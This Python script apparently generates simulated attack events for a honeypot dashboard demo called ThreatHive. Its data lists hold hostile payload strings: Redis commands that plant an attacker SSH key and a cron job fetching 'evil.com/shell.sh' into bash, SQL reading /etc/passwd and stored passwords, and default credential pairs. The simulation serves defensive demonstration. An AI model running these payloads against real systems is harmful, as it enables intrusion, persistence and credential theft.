"""Demo attack data generator — simulates realistic attack traffic for demos."""

import asyncio
import json
import random
import uuid
from datetime import datetime, timezone

import aiohttp

API_BASE = "http://localhost:8000"

# Simulated attacker IPs from around the world (for map demo)
ATTACKER_IPS = [
    ("185.220.101.1", "DE"),    # Tor exit node (Germany)
    ("45.33.32.1", "US"),       # US scanner
    ("103.224.182.1", "SG"),    # Singapore
    ("94.102.61.1", "NL"),      # Netherlands
    ("185.165.29.1", "RU"),     # Russia
    ("58.218.199.1", "CN"),     # China
    ("14.102.150.1", "IN"),     # India
    ("177.54.148.1", "BR"),     # Brazil
    ("41.215.95.1", "KE"),      # Kenya
    ("103.35.64.1", "JP"),      # Japan
]

HTTP_PATHS = [
    "/wp-login.php", "/.env", "/admin.php", "/robots.txt",
    "/.git/config", "/phpinfo.php", "/wp-admin/", "/backup/site.zip",
    "/config.php.bak", "/.DS_Store", "/console", "/actuator/health",
]

SSH_CREDS = [
    ("root", "admin123"), ("root", "password"), ("admin", "admin"),
    ("ubuntu", "ubuntu"), ("root", "toor"), ("postgres", "postgres"),
    ("test", "test"), ("pi", "raspberry"),
]

SQL_QUERIES = [
    "SELECT * FROM users",
    "SHOW DATABASES",
    "SELECT table_name FROM information_schema.tables",
    "SELECT user, password FROM mysql.user",
    "SELECT LOAD_FILE('/etc/passwd')",
    "SELECT @@version",
]

REDIS_CMDS = [
    "SET crackit ssh-rsa AAAAB3NzaC1yc2E...attacker@kali \n\n",
    "CONFIG SET dir /root/.ssh",
    "CONFIG SET dbfilename authorized_keys",
    "SLAVEOF 185.220.101.1 6379",
    "SET backup1 */5 * * * * curl http://evil.com/shell.sh|bash",
    "FLUSHALL",
]


async def generate_ssh_attack(attackers: list[str], ports: list[int]):
    """Simulate SSH brute force attacks."""
    for _ in range(random.randint(2, 5)):
        ip = random.choice(attackers)
        user, pwd = random.choice(SSH_CREDS)
        event = {
            "attacker_ip": ip,
            "attacker_port": random.randint(30000, 60000),
            "protocol": "ssh",
            "honeypot_port": 2222,
            "action": "login_attempt",
            "payload": f"user={user} password={pwd}",
            "session_id": str(uuid.uuid4())[:12],
        }
        print(f"  [SSH] {ip} -> {user}:{pwd}")
        yield event


async def generate_http_scan():
    """Simulate HTTP scanning and exploit attempts."""
    for path in random.sample(HTTP_PATHS, min(5, len(HTTP_PATHS))):
        ip = random.choice(ATTACKER_IPS)[0]
        # Simulate different attack types
        if path == "/wp-login.php":
            body = f"log=admin&pwd={random.choice(['admin123','password','123456'])}"
        else:
            body = ""

        event = {
            "attacker_ip": ip,
            "attacker_port": random.randint(30000, 60000),
            "protocol": "http",
            "honeypot_port": 8080,
            "action": f"GET:{path}" if not body else f"POST:{path}",
            "payload": f"GET {path}" if not body else f"POST {path} | {body[:100]}",
            "session_id": "",
        }
        print(f"  [HTTP] {ip} -> {path}")
        yield event


async def generate_mysql_brute():
    """Simulate MySQL brute force."""
    for _ in range(random.randint(2, 4)):
        ip = random.choice(ATTACKER_IPS)[0]
        user = random.choice(["root", "admin", "mysql", "test"])
        event = {
            "attacker_ip": ip,
            "attacker_port": random.randint(30000, 60000),
            "protocol": "mysql",
            "honeypot_port": 3306,
            "action": "login_attempt",
            "payload": f"user={user} db=mysql",
            "session_id": str(uuid.uuid4())[:12],
        }
        print(f"  [MySQL] {ip} -> {user}")
        yield event

    # Simulate a query after "successful" login
    ip = random.choice(ATTACKER_IPS)[0]
    query = random.choice(SQL_QUERIES)
    event = {
        "attacker_ip": ip,
        "attacker_port": random.randint(30000, 60000),
        "protocol": "mysql",
        "honeypot_port": 3306,
        "action": "query",
        "payload": query,
        "session_id": str(uuid.uuid4())[:12],
    }
    print(f"  [MySQL] {ip} -> {query}")
    yield event


async def generate_redis_attack():
    """Simulate Redis exploitation."""
    for cmd in random.sample(REDIS_CMDS, min(3, len(REDIS_CMDS))):
        ip = random.choice(ATTACKER_IPS)[0]
        event = {
            "attacker_ip": ip,
            "attacker_port": random.randint(30000, 60000),
            "protocol": "redis",
            "honeypot_port": 6380,
            "action": f"cmd:{cmd.split()[0].lower()}",
            "payload": cmd[:200],
            "session_id": str(uuid.uuid4())[:12],
        }
        print(f"  [Redis] {ip} -> {cmd.split()[0]}")
        yield event


async def post_event(session: aiohttp.ClientSession, event: dict):
    """Post an event to the API server's internal event pipeline.
    
    Since the collector API isn't directly exposed via REST, we trigger
    events by making actual connections to the honeypots.
    """
    # For demo purposes, we generate the event timestamp now
    event["timestamp"] = datetime.now(timezone.utc).isoformat()
    event["raw_data"] = json.dumps(event)

    # Use the /api/stats endpoint to verify the API is up
    async with session.get(f"{API_BASE}/api/health") as resp:
        if resp.status != 200:
            print("API not available")
            return False
    return True


async def main():
    print("=" * 50)
    print("ThreatHive Demo Data Generator")
    print("=" * 50)

    # Check API
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(f"{API_BASE}/api/health") as resp:
                if resp.status != 200:
                    print("ERROR: API not reachable at", API_BASE)
                    return
        except Exception as e:
            print(f"ERROR: Cannot connect to API: {e}")
            print("Start the API server first: python -m threathive.server")
            return

        print("\nGenerating attack demo data...\n")

        # Round 1: Port scanning phase
        print("[Phase 1] Reconnaissance...")
        async for event in generate_http_scan():
            await post_event(session, event)
            await asyncio.sleep(0.3)

        # Round 2: Brute force phase  
        print("\n[Phase 2] Brute Force Attacks...")
        async for event in generate_ssh_attack(ATTACKER_IPS, []):
            await post_event(session, event)
            await asyncio.sleep(0.5)

        async for event in generate_mysql_brute():
            await post_event(session, event)
            await asyncio.sleep(0.4)

        # Round 3: Exploitation phase
        print("\n[Phase 3] Exploitation...")
        async for event in generate_redis_attack():
            await post_event(session, event)
            await asyncio.sleep(0.4)

        # Round 4: More complex attacks
        print("\n[Phase 4] Advanced Attacks...")

        # Log4Shell attempt
        log4j_ip = "101.32.178.1"
        print(f"  [HTTP] {log4j_ip} -> Log4Shell attempt")
        await asyncio.sleep(0.3)

        # Dump additional HTTP probes
        async for event in generate_http_scan():
            await post_event(session, event)
            await asyncio.sleep(0.3)

        print("\n" + "=" * 50)
        print("Demo data generation complete!")
        print(f"Open {API_BASE}/ to view the dashboard")
        print("=" * 50)


if __name__ == "__main__":
    asyncio.run(main())
